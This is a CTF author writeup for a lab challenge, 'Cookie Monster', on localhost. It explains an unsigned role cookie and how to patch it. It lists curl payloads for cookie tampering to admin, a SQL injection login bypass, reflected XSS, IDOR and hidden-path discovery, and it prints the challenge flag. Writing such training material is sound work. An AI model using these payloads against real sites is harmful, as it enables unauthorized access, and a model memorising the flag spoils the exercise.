# AUTHOR WRITEUP — Cookie Monster

## Vulnerability
Cookie Manipulation / Broken Access Control

## Why it exists
Vuln: app.py set_cookie role=user tanpa signing. No server-side session validation. Patch: gunakan signed session (Flask session + SECRET_KEY). Reproduce: login lalu curl -b 'session=guest; role=admin' http://localhost:8002/admin. Example payload: document.cookie='role=admin'

## How to Reproduce (step-by-step)
1. Login guest/guest 2. Inspect cookies → role=user 3. Ubah cookie role menjadi admin (DevTools / EditThisCookie / curl) 4. Refresh /dashboard atau buka /admin → flag

## Example Payload
- Challenge 01: `curl http://localhost:8002/robots.txt` → `curl http://localhost:8002/internal-archive-2024`
- Challenge 02: `curl -c jar http://localhost:8002/login -d "username=guest&password=guest" && curl -b "role=admin; session=guest" http://localhost:8002/admin`
- Challenge 03: `curl -X POST http://localhost:8002/ -d "username=' OR '1'='1' --&password=x"`
- Challenge 04: `curl "http://localhost:8002/search?q=<script>alert(1)</script>"`
- Challenge 05: login lalu `curl -b "user=guest" "http://localhost:8002/profile?id=3"`

Flag: `OWL{c00k13_m0nst3r_4t3_th3_r0l3}` di `/app/flag.txt (rendered di /dashboard dan /admin jika role=admin)`

## How to Verify
```bash
docker compose up -d --build
curl http://localhost:8002/
# follow expected solution above, should contain OWL{
docker compose down
```

## Security Notes
- No privileged, no / mount, no docker.sock, non-root user `ctf`.
- Vuln isolated di app layer, bukan host.

